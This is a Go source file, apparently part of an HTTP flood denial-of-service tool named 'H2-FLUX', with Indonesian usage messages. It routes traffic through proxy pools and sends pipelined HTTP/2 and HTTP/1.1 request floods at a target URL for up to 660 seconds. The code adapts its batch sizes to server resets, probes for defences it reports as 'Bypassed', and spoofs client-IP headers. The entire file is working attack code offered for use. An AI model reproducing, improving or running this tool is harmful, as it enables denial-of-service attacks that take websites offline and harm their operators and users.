	if cfg.Supported.TrueClientIP && rng.IntN(4) == 0 {
		h = append(h, headerItem{"true-client-ip", fakeIP(rng)})
	}

	if rng.IntN(3) == 0 {
		if rng.IntN(2) == 0 {
			h = append(h, headerItem{"x-forwarded-for", fakeIP(rng)})
		} else {
			h = append(h, headerItem{"x-forwarded-for", fakeIP(rng) + ", " + fakeIP(rng)})
		}
	}
	if rng.IntN(3) == 0 {
		h = append(h, headerItem{"x-real-ip", fakeIP(rng)})
	}

	if cfg.MaxHeader > 0 && rng.IntN(3) == 0 {
		total := 0
		for _, item := range h {
			total += len(item.name) + len(item.value) + 32
		}
		maxSize := cfg.MaxHeader - 20
		if maxSize > 2048 {
			maxSize = 2048
		}
		if maxHeaderList > 0 {
			remaining := int(maxHeaderList) - total - 48
			if remaining < maxSize {
				maxSize = remaining
			}
		}
		if maxSize > 512 {
			size := 512 + rng.IntN(maxSize-512)
			h = append(h, headerItem{"x-large-data", RST(rng, size)})
		}
	}

	return h
}

type pendingReq struct {
	headers  []headerItem
	tries    int
	streamID uint32
}

func trimPending(pending []pendingReq) []pendingReq {
	if len(pending) <= MaxPendingQueue {
		return pending
	}
	n := len(pending) - MaxPendingQueue
	copy(pending, pending[n:])
	return pending[:MaxPendingQueue]
}

var pbufPool = sync.Pool{
	New: func() interface{} { return new(bytes.Buffer) },
}

var wireBufPool = sync.Pool{
	New: func() interface{} { return bytes.NewBuffer(make([]byte, 0, 16384)) },
}

func newWorkerRng() *rand.Rand {
	seed := uint64(time.Now().UnixNano())
	seed2 := rand.Uint64()
	return rand.New(rand.NewPCG(seed, seed2))
}

func initConnPool(ctx context.Context, host string, size int) {
	connPool = make(chan *H2Conn, size)
	for i := 0; i < size; i++ {
		go poolFiller(ctx, host)
	}
}

func poolFiller(ctx context.Context, host string) {
	for ctx.Err() == nil {
		if len(connPool) >= cap(connPool) {
			select {
			case <-ctx.Done():
				return
			case <-time.After(500 * time.Millisecond):
				continue
			}
		}

		conn := dialFreshConn(ctx, host)
		if conn == nil {
			select {
			case <-ctx.Done():
				return
			case <-time.After(500 * time.Millisecond):
				continue
			}
		}

		select {
		case connPool <- conn:
		case <-ctx.Done():
			conn.close()
			conn.drainWG.Wait()
			return
		}
	}
}

func dialFreshConn(ctx context.Context, host string) *H2Conn {
	proxy := pickProxyGlobal()
	conn, err := openH2Conn(ctx, host, proxy)
	if err != nil {
		return nil
	}
	conn.drainWG.Add(1)
	go func() {
		defer conn.drainWG.Done()
		conn.drain(ctx)
	}()
	conn.waitSettings(ctx, SettingsWaitMs*time.Millisecond)
	return conn
}

func getWarmConn(ctx context.Context, host string) *H2Conn {
	if connPool != nil {
		for {
			select {
			case c := <-connPool:
				if !c.isClosed() && !c.hadGoaway() {
					return c
				}
				c.close()
				c.drainWG.Wait()
			default:
				return dialFreshConn(ctx, host)
			}
		}
	}
	return dialFreshConn(ctx, host)
}

func attackWorker(ctx context.Context, host, path string, cfg probeConfig, wg *sync.WaitGroup) {
	defer wg.Done()
	rng := newWorkerRng()

	pending := make([]pendingReq, 0, MaxPendingQueue)
	batch := make([]pendingReq, 0, MaxBatchCap)

	for ctx.Err() == nil {
		conn := getWarmConn(ctx, host)
		if conn == nil {
			backoff := 500*time.Millisecond + time.Duration(rng.IntN(1000))*time.Millisecond
			select {
			case <-ctx.Done():
				return
			case <-time.After(backoff):
			}
			continue
		}

		disarm := closeOnCancel(ctx, conn.tlsConn)

		gotSettings := conn.waitSettings(ctx, SettingsWaitMs*time.Millisecond)

		inFlight := make(map[uint32]pendingReq, MaxInFlightTrack)
		inFlightRing := make([]uint32, MaxInFlightTrack)
		inFlightPos := 0
		firstBatch := true
		calmBatches := 0
		prevRSTTotal := int32(0)

	connLoop:
		for ctx.Err() == nil && !conn.isClosed() {
		refusedDrain:
			for {
				select {
				case sid := <-conn.refusedCh:
					if p, ok := inFlight[sid]; ok {
						delete(inFlight, sid)
						if p.tries < MaxRetries {
							p.tries++
							pending = append(pending, p)
						}
					}
				default:
					break refusedDrain
				}
			}

			if conn.hadGoaway() {
				break connLoop
			}

			curRSTTotal := atomic.LoadInt32(&conn.rstCalmCount) + atomic.LoadInt32(&conn.rstRefusedCount)
			if curRSTTotal > prevRSTTotal {
				calmBatches = 0
				prevRSTTotal = curRSTTotal
			} else {
				calmBatches++
				if calmBatches >= RSTCalmBatchesThr {
					conn.raiseAdaptiveBatch(2)
					calmBatches = 0
				}
			}

			if calmBatches >= FastJumpCalmThr &&
				atomic.LoadInt32(&conn.rstCalmCount) == 0 &&
				atomic.LoadInt32(&conn.rstRefusedCount) == 0 {
				conn.jumpAdaptiveBatch()
				calmBatches = 0
			}

			maxConc := int(atomic.LoadUint32(&conn.maxConcurrentStreams))
			if maxConc <= 0 {
				maxConc = 100
			}

			batchTarget := conn.getAdaptiveBatch()
			if batchTarget > maxConc {
				batchTarget = maxConc
			}
			if firstBatch && !gotSettings && batchTarget > InitialBatchTarget {
				batchTarget = InitialBatchTarget
			}

			batch = batch[:0]
			for len(pending) > 0 && len(batch) < batchTarget {
				p := pending[0]
				pending = pending[1:]
				if p.tries < MaxRetries {
					p.tries++
					batch = append(batch, p)
				}
			}
			mhl := atomic.LoadUint32(&conn.maxHeaderListSize)
			for len(batch) < batchTarget {
				batch = append(batch, pendingReq{
					headers: generateRequest(rng, host, path, cfg, mhl),
					tries:   0,
				})
			}

		waitLoop:
			for int(atomic.LoadInt32(&conn.activeStreams))+len(batch) > maxConc {
				if conn.isClosed() || conn.hadGoaway() {
					break connLoop
				}
				select {
				case <-conn.streamDoneCh:
				case <-ctx.Done():
					break waitLoop
				case <-time.After(100 * time.Millisecond):
				}
				if ctx.Err() != nil {
					break waitLoop
				}
			}
			if ctx.Err() != nil {
				break connLoop
			}

			wireBuf := wireBufPool.Get().(*bytes.Buffer)
			wireBuf.Reset()
			mfs := atomic.LoadUint32(&conn.maxFrameSize)
			if mfs == 0 {
				mfs = 16384
			}
			written := 0
			for i := range batch {
				sid, ok := conn.nextStreamID()
				if !ok {
					for j := i; j < len(batch); j++ {
						if batch[j].tries < MaxRetries {
							pending = append(pending, batch[j])
						}
					}
					pending = trimPending(pending)
					break
				}
				pbuf := pbufPool.Get().(*bytes.Buffer)
				pbuf.Reset()
				conn.encoder.EncodeHeaders(batch[i].headers, pbuf)
				buildHeadersFrameSafe(sid, pbuf.Bytes(), wireBuf, mfs)
				if pbuf.Cap() <= 8192 {
					pbufPool.Put(pbuf)
				}
				batch[i].streamID = sid
				written++
			}

			if written == 0 {
				if wireBuf.Cap() <= 65536 {
					wireBufPool.Put(wireBuf)
				}
				break connLoop
			}

			atomic.AddInt32(&conn.activeStreams, int32(written))

			writeErr := conn.writeRaw(wireBuf.Bytes())
			if wireBuf.Cap() <= 65536 {
				wireBufPool.Put(wireBuf)
			}
			if writeErr != nil {
				for i := 0; i < written; i++ {
					conn.signalStreamDone()
					if batch[i].tries < MaxRetries {
						pending = append(pending, batch[i])
					}
				}
				pending = trimPending(pending)
				break connLoop
			}

			rpsSent.Add(int64(written))

			for i := 0; i < written; i++ {
				sid := batch[i].streamID
				oldSid := inFlightRing[inFlightPos]
				if oldSid != 0 {
					delete(inFlight, oldSid)
				}
				inFlight[sid] = batch[i]
				inFlightRing[inFlightPos] = sid
				inFlightPos = (inFlightPos + 1) % MaxInFlightTrack
			}

			firstBatch = false
		}

		if conn.hadGoaway() {
			lastID := atomic.LoadUint32(&conn.lastGoawayStream)
			for sid, p := range inFlight {
				if sid > lastID && p.tries < MaxRetries {
					p.tries++
					pending = append(pending, p)
				}
			}
			pending = trimPending(pending)
		}

		disarm()
		conn.close()
		conn.drainWG.Wait()
	}
}

func h2HeadersToH1(headers []headerItem, host string) []byte {
	var method string
	var finalPath string
	var otherHeaders []headerItem

	for _, h := range headers {
		switch h.name {
		case ":method":
			method = h.value
		case ":path":
			finalPath = h.value
		case ":authority", ":scheme":
		default:
			otherHeaders = append(otherHeaders, h)
		}
	}
	if method == "" {
		method = "GET"
	}
	if finalPath == "" {
		finalPath = "/"
	}

	var buf bytes.Buffer
	buf.WriteString(method)
	buf.WriteByte(' ')
	buf.WriteString(finalPath)
	buf.WriteString(" HTTP/1.1\r\n")
	buf.WriteString("host: ")
	buf.WriteString(host)
	buf.WriteString("\r\n")
	for _, h := range otherHeaders {
		buf.WriteString(h.name)
		buf.WriteString(": ")
		buf.WriteString(h.value)
		buf.WriteString("\r\n")
	}
	buf.WriteString("\r\n")
	return buf.Bytes()
}

func readH1Response(conn net.Conn, reader *bufio.Reader) (int, error) {
	conn.SetReadDeadline(time.Now().Add(8 * time.Second))
	defer conn.SetReadDeadline(time.Time{})

	for {
		statusLine, err := reader.ReadString('\n')
		if err != nil {
			return 0, err
		}
		if !strings.HasPrefix(statusLine, "HTTP/") {
			return 0, fmt.Errorf("bad status line: %q", statusLine)
		}

		parts := strings.SplitN(strings.TrimSpace(statusLine), " ", 3)
		if len(parts) < 2 {
			return 0, fmt.Errorf("bad status line: %q", statusLine)
		}
		status, err := strconv.Atoi(parts[1])
		if err != nil {
			return 0, err
		}

		var contentLength int64 = -1
		var chunked bool
		var connectionClose bool

		for {
			hl, err := reader.ReadString('\n')
			if err != nil {
				return status, err
			}
			trimmed := strings.TrimRight(hl, "\r\n")
			if trimmed == "" {
				break
			}
			lower := strings.ToLower(trimmed)
			if strings.HasPrefix(lower, "content-length:") {
				v := strings.TrimSpace(trimmed[len("content-length:"):])
				if n, err := strconv.ParseInt(v, 10, 64); err == nil {
					contentLength = n
				}
			} else if strings.HasPrefix(lower, "transfer-encoding:") && strings.Contains(lower, "chunked") {
				chunked = true
			} else if strings.HasPrefix(lower, "connection:") && strings.Contains(lower, "close") {
				connectionClose = true
			}
		}

		if status >= 100 && status < 200 {
			continue
		}

		if chunked {
			for {
				line, err := reader.ReadString('\n')
				if err != nil {
					return status, err
				}
				line = strings.TrimSpace(line)
				if idx := strings.Index(line, ";"); idx >= 0 {
					line = line[:idx]
				}
				size, err := strconv.ParseInt(line, 16, 64)
				if err != nil {
					return status, err
				}
				if size == 0 {
					for {
						tl, err := reader.ReadString('\n')
						if err != nil {
							return status, err
						}
						if tl == "\r\n" || tl == "\n" {
							break
						}
					}
					break
				}
				if _, err := io.CopyN(io.Discard, reader, size); err != nil {
					return status, err
				}
				reader.ReadString('\n')
			}
		} else if contentLength >= 0 {
			if contentLength > 0 {
				if _, err := io.CopyN(io.Discard, reader, contentLength); err != nil {
					return status, err
				}
			}
		} else if status == 204 || status == 304 {
		} else {
			return status, fmt.Errorf("ambiguous body length")
		}

		if connectionClose {
			return status, errConnClose
		}
		return status, nil
	}
}

func attackWorkerH1(ctx context.Context, host, path string, cfg probeConfig, wg *sync.WaitGroup) {
	defer wg.Done()
	rng := newWorkerRng()

	for ctx.Err() == nil {
		conn, err := dialTLS(ctx, host, []string{"http/1.1"}, pickProxy(rng))
		if err != nil {
			select {
			case <-ctx.Done():
				return
			case <-time.After(500*time.Millisecond + time.Duration(rng.IntN(1000))*time.Millisecond):
			}
			continue
		}
		disarm := closeOnCancel(ctx, conn)
		reader := bufio.NewReaderSize(conn, 8192)

		for ctx.Err() == nil {
			var batchBuf bytes.Buffer
			for i := 0; i < H1PipelineDepth; i++ {
				headers := generateRequest(rng, host, path, cfg, 0)
				batchBuf.Write(h2HeadersToH1(headers, host))
			}

			conn.SetWriteDeadline(time.Now().Add(5 * time.Second))
			if _, err := conn.Write(batchBuf.Bytes()); err != nil {
				break
			}
			conn.SetWriteDeadline(time.Time{})
			rpsSent.Add(int64(H1PipelineDepth))

			failed := false
			for i := 0; i < H1PipelineDepth; i++ {
				_, err := readH1Response(conn, reader)
				if err != nil {
					failed = true
					break
				}
				rpsDone.Add(1)
			}
			if failed {
				break
			}
		}

		disarm()
		conn.SetWriteDeadline(time.Now().Add(time.Second))
		conn.Close()
	}
}

func runAttack(tgt string, dur int) {
	parsed, err := url.Parse(tgt)
	if err != nil {
		fmt.Println("invalid target")
		return
	}
	host := parsed.Hostname()
	if strings.HasPrefix(host, "www.") {
		host = host[4:]
	}
	path := parsed.Path
	if path == "" {
		path = "/"
	}

	fmt.Println("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")

	cfg := probeConfig{}
	var wg sync.WaitGroup
	wg.Add(8)
	var (
		probeDone int
		probeMu   sync.Mutex
	)
	probe := func(name string, fn func()) {
		defer wg.Done()
		var panicked bool
		var panicMsg interface{}
		func() {
			defer func() {
				if r := recover(); r != nil {
					panicked = true
					panicMsg = r
				}
			}()
			fn()
		}()
		probeMu.Lock()
		probeDone++
		d := probeDone
		probeMu.Unlock()
		if panicked {
			fmt.Printf("[ Panic ] ▶ [ %-10s ] ▶ [ %v ]\n", name, panicMsg)
		} else {
			fmt.Printf("[ Bypassed ] ▶ [ %-10s ] ▶ [ %d%% ]\n", name, (d*100)/8)
		}
	}
	go probe("PMP", func() { cfg.MaxPath = PMP(host, path) })
	go probe("PMH", func() { cfg.MaxHeader = PMH(host, path) })
	go probe("PHR", func() { cfg.Supported = PHR(host, path) })
	go probe("HSP", func() { cfg.HTTPVersion = HSUPPORT(host) })
	go probe("ORIGINREF", func() { cfg.ValidOriginReferers = ORIGIN_REFERER(host, path) })
	go probe("UA", func() { cfg.ValidUAs = UA_TEST(host, path) })
	go probe("ENCOD", func() { cfg.ValidEncodings = ENCOD(host, path) })
	go probe("CACHE", func() { cfg.ValidCache = CACH(host, path) })
	wg.Wait()

	validProfiles := make([]BPF, 0, len(PFS))
	for _, p := range PFS {
		if len(cfg.ValidUAs) == 0 || contains(cfg.ValidUAs, p.UA) {
			validProfiles = append(validProfiles, p)
		}
	}
	if len(validProfiles) == 0 {
		validProfiles = PFS
	}
	cfg.ValidProfiles = validProfiles

	if cfg.HTTPVersion != "H1" && cfg.HTTPVersion != "H2" {
		cfg.HTTPVersion = "H1"
	}

	fmt.Println("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n")

	fmt.Printf("%s", MASA_DEPAN_NYA)
	fmt.Println("\n:::::::-.  :::::::::      .,~:::::    .:::.")
	fmt.Printf("%s", PUNYA_LU_PUCAT)
	fmt.Println(" ;;,   `';,'`````;;;    ,;;;'````'   ,;'``;.")
	fmt.Printf("%s", PUNYAMU)
	fmt.Println(" `[[     [[    .n[['    [[[          ''  ,['")
	fmt.Printf("%s", PUCAT)
	fmt.Println("  $$,    $$  ,$$P\" cccc $$$          .c$$P'")
	fmt.Printf("%s", MERAH)
	fmt.Println("  888_,o8P',888bo,_     `88bo,__,o, d88 _,oo,")
	fmt.Printf("%s", CANDY)
	fmt.Println("  MMMMP\"`   `\"\"*UMM       \"YUMMMMMP\"MMMUP*\"^^")
	fmt.Printf("%s", HAPUS)
	fmt.Printf("%s━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━%s\n", MERAH, HAPUS)

	printInfo := func(label, value, status string) {
		if status != "" {
			fmt.Printf("%s〇%s %s%s%s %s:%s %s%s%s %s[%s%s%s]\n",
				IJO, HAPUS, PUTIH, label, HAPUS, MERAH, HAPUS,
				PUTIH, value, HAPUS, MERAH, IJO, status, MERAH)
		} else {
			fmt.Printf("%s〇%s %s%s%s %s:%s %s%s%s\n",
				IJO, HAPUS, PUTIH, label, HAPUS, MERAH, HAPUS, PUTIH, value, HAPUS)
		}
	}
	printInfo("Author", "Diz Flyze Ofc              ", "True")
	printInfo("Target", host, "")
	printInfo("Port  ", "443                        ", "True")
	printInfo("Method", fmt.Sprintf("%-24s   ", "H2-FLUX"), "True")
	printInfo("Worker", fmt.Sprintf("%d                       ", Workers), "True")
	printInfo("Batch ", fmt.Sprintf("%d                         ", BatchSize), "True")
	if len(proxyPool) > 0 {
		printInfo("Proxy ", fmt.Sprintf("%-27d", len(proxyPool)), "True")
		printInfo("Proto ", fmt.Sprintf("%-27s", defaultProxyScheme), "True")
	} else {
		printInfo("Proxy ", "DIRECT             ", "")
	}
	printInfo("HTTP  ", fmt.Sprintf("%-24s   ", cfg.HTTPVersion), "True")
	fmt.Printf("%s━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━%s\n", MERAH, HAPUS)

	ctx, cancel := context.WithTimeout(context.Background(), time.Duration(dur)*time.Second)
	defer cancel()

	if cfg.HTTPVersion == "H2" {
		initConnPool(ctx, host, PoolSize)
	}

	start := time.Now()
	go func() {
		ticker := time.NewTicker(time.Second)
		defer ticker.Stop()
		for {
			select {
			case <-ctx.Done():
				return
			case <-ticker.C:
				el := int(time.Since(start).Seconds())
				sentSec := rpsSent.Swap(0)
				doneSec := rpsDone.Swap(0)
				fmt.Printf("\r%s〇%s %sTime  %s %s:%s %s%02d/%ds%s  %s[%s%s%s]  %sRPS %d/%d%s\033[K",
					IJO, HAPUS, PUTIH, HAPUS, MERAH, HAPUS,
					PUTIH, el, dur, HAPUS,
					MERAH, IJO, "True", MERAH,
					PUTIH, sentSec, doneSec, HAPUS)
			}
		}
	}()

	var wg2 sync.WaitGroup
	for i := 0; i < Workers; i++ {
		wg2.Add(1)
		if cfg.HTTPVersion == "H2" {
			go attackWorker(ctx, host, path, cfg, &wg2)
		} else {
			go attackWorkerH1(ctx, host, path, cfg, &wg2)
		}
	}

	sig := make(chan os.Signal, 1)
	signal.Notify(sig, syscall.SIGINT, syscall.SIGTERM)
	doneCh := make(chan struct{})
	go func() {
		wg2.Wait()
		close(doneCh)
	}()
	select {
	case <-sig:
		cancel()
		<-doneCh
	case <-doneCh:
	}
	fmt.Println()
}

func main() {
	proxyFlag := flag.String("proxy", "http", "proxy type: http or socks5")
	flag.Parse()

	s := strings.ToLower(*proxyFlag)
	if s == "socks5" || s == "socks5h" {
		defaultProxyScheme = s
	} else {
		defaultProxyScheme = "http"
	}

	loadProxies()

	args := flag.Args()
	if len(args) < 1 {
		fmt.Println("Cara pakai: new.go [-proxy http|socks5] <target> <duration>")
		os.Exit(1)
	}

	tgt := args[0]
	dur := 0
	if len(args) >= 2 {
		if d, err := strconv.Atoi(args[1]); err == nil && d > 0 {
			if d > 660 {
				fmt.Println("Durasi maksimal 660s")
				dur = 660
			} else {
				dur = d
			}
		}
	}
	if dur == 0 {
		dur = 660
	}
	runAttack(tgt, dur)
}
